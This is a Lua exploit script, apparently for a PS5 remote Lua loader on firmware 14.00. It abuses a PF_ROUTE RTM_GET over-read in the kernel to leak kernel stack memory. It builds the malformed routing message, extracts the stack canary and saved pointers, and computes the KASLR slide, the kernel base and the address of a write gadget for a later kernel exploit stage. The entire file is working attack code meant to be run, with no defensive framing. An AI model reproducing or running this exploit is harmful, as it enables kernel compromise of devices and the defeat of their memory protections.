-- F12 RTM_GET KASLR + canary leak, ported to the GAME process (remote_lua_loader, PS5 Slim 14.00).
--
-- Unprivileged PF_ROUTE RTM_GET over-read (FreeBSD-SA-26:05.route). RTA_AUTHOR (slot 6) is echoed verbatim;
-- sa_len=0xff forces SA_SIZE=0x100 bcopy'd out of a 128B stack buffer -> leaks adjacent kernel stack. At
-- author+0xa8 sits saved r15 = &__stack_chk_guard (unslid 0xffffffff83b5c310) -> slide = r15 - that, 64KB-
-- aligned. Canary (__stack_chk_guard) at author+0x80, cross-checked vs author+0x20. This is the prerequisite
-- for any kernel-addressed F7 fire (places the CFI write gadget at KERNEL_BASE+0x4277a0).
--
-- 64-BIT TRAP: never subtract full qwords (LuaJIT doubles lose precision). r15 high32 is 0xffffffff and
-- 0x83b5c310+slide stays < 2^32, so compute slide = r15_lo32 - 0x83b5c310 entirely in 32-bit space.
-- Run: python3 send_lua.py 192.168.48.93 9026 f12_leak.lua

syscall.resolve({
  getpid = 20, close = 6, socket = 97, setsockopt = 105, write = 4, nanosleep = 240, recvfrom = 29,
})

local AF_ROUTE, SOCK_RAW, AF_INET, AF_INET6 = 17, 3, 2, 0x1c
local SOL_SOCKET, SO_USELOOPBACK = 0xffff, 0x40
local RTM_VERSION, RTM_GET = 5, 4
local RTA_DST, RTA_GENMASK, RTA_AUTHOR = 0x1, 0x8, 0x40
local RTM_HDR, MSG_DONTWAIT = 0x98, 0x80
local GUARD_LO = 0x83b5c310           -- low32 of 0xffffffff83b5c310
local TEXTBASE_LO = 0x80210000        -- low32 of 0xffffffff80210000
local GADGET_RVA = 0x4277a0           -- F7 CFI write gadget RVA (14.22, predicted 14.00)

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function rb(p) return num(memory.read_byte(p)) end
local function rd(p) return num(memory.read_dword(p)) end
local function hx(v) return string.format("0x%x", v) end

function main()
  print("[F12] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))

  local fd = num(syscall.socket(AF_ROUTE, SOCK_RAW, 0))
  if not (fd >= 0 and fd < 0x10000) then print("[F12] socket(PF_ROUTE) FAILED fd=" .. fd .. " err=" .. errstr()); return end

  local one = memory.alloc(4); memory.write_dword(one, 1)
  local so = num(syscall.setsockopt(fd, SOL_SOCKET, SO_USELOOPBACK, one, 4))
  print(string.format("[F12] fd=%d setsockopt(SO_USELOOPBACK)=%d", fd, so))

  -- build RTM_GET
  local dst_off, genmask_off = RTM_HDR, RTM_HDR + 0x10
  local author_off = genmask_off + 0x100           -- 0x1a8
  local msglen = author_off + 0x100                -- 0x2a8
  local msg = memory.alloc(msglen); zero(msg, msglen)
  memory.write_word(msg + 0x00, msglen)
  memory.write_byte(msg + 0x02, RTM_VERSION)
  memory.write_byte(msg + 0x03, RTM_GET)
  memory.write_dword(msg + 0x0c, RTA_DST + RTA_GENMASK + RTA_AUTHOR)   -- 0x49
  memory.write_dword(msg + 0x14, 0x13371337)
  memory.write_byte(msg + dst_off + 0x00, 0x10)
  memory.write_byte(msg + dst_off + 0x01, AF_INET)
  memory.write_dword(msg + dst_off + 0x04, 0x0100007f)                 -- 127.0.0.1
  memory.write_byte(msg + genmask_off + 0x00, 0xff)
  memory.write_byte(msg + author_off + 0x00, 0xff)                     -- sin6_len
  memory.write_byte(msg + author_off + 0x01, AF_INET6)                 -- sin6_family

  local wr = num(syscall.write(fd, msg, msglen))
  print(string.format("[F12] write=%d (want 0x%x)", wr, msglen))

  local ts = memory.alloc(0x10); memory.write_qword(ts, 0); memory.write_qword(ts + 8, 10000000)
  local reply_cap = 0x800
  local reply = memory.alloc(reply_cap)

  local got = -1
  for attempt = 1, 5 do
    syscall.nanosleep(ts, 0)
    zero(reply, reply_cap)
    got = num(syscall.recvfrom(fd, reply, reply_cap, MSG_DONTWAIT, 0, 0))
    if got > 0 then break end
  end
  print(string.format("[F12] recvfrom=%d err=%s", got, errstr()))
  if got <= 0 then print("[F12] no reply (got<=0) — PF_ROUTE reply not delivered"); syscall.close(fd); return end

  -- find AUTHOR sockaddr: sa_len=0xff, family=0x1c
  local author = -1
  for i = RTM_HDR, got - 2 do
    if rb(reply + i) == 0xff and rb(reply + i + 1) == AF_INET6 then author = i; break end
  end
  if author < 0 then print("[F12] AUTHOR sockaddr not found — over-read did not fire"); syscall.close(fd); return end
  print("[F12] author@0x" .. string.format("%x", author))

  -- canary @ author+0x80, cross-check @ author+0x20
  local c_lo, c_hi = rd(reply + author + 0x80), rd(reply + author + 0x84)
  local c2_lo, c2_hi = rd(reply + author + 0x20), rd(reply + author + 0x24)
  local cmatch = (c_lo == c2_lo and c_hi == c2_hi)
  print(string.format("[F12] CANARY=0x%08x%08x frame2match=%s", c_hi, c_lo, tostring(cmatch)))

  -- r15 = &guard @ author+0xa8
  local r_lo, r_hi = rd(reply + author + 0xa8), rd(reply + author + 0xa4 + 4)
  r_hi = rd(reply + author + 0xac)
  local slide = r_lo - GUARD_LO
  local aligned = (r_hi == 0xffffffff) and (slide > 0) and (slide % 0x10000 == 0)
  print(string.format("[F12] r15=0x%08x%08x  slide=0x%x aligned=%s", r_hi, r_lo, slide, tostring(aligned)))
  if aligned then
    local base_lo = TEXTBASE_LO + slide
    local gadget_lo = base_lo + GADGET_RVA
    print(string.format("[F12] KERNEL_BASE=0xffffffff%08x  F7_write_gadget=0xffffffff%08x", base_lo, gadget_lo))
    print("[F12] *** KASLR DEFEATED in game process ***")
  end

  -- dump a few candidate kptrs around the leak for cross-check
  for o = 0x20, 0xb8, 8 do
    local lo, hi = rd(reply + author + o), rd(reply + author + o + 4)
    if hi == 0xffffffff and lo ~= 0 then print(string.format("[F12]   +0x%x = 0xffffffff%08x", o, lo)) end
  end

  syscall.close(fd)
  print("[F12] done")
end

main()
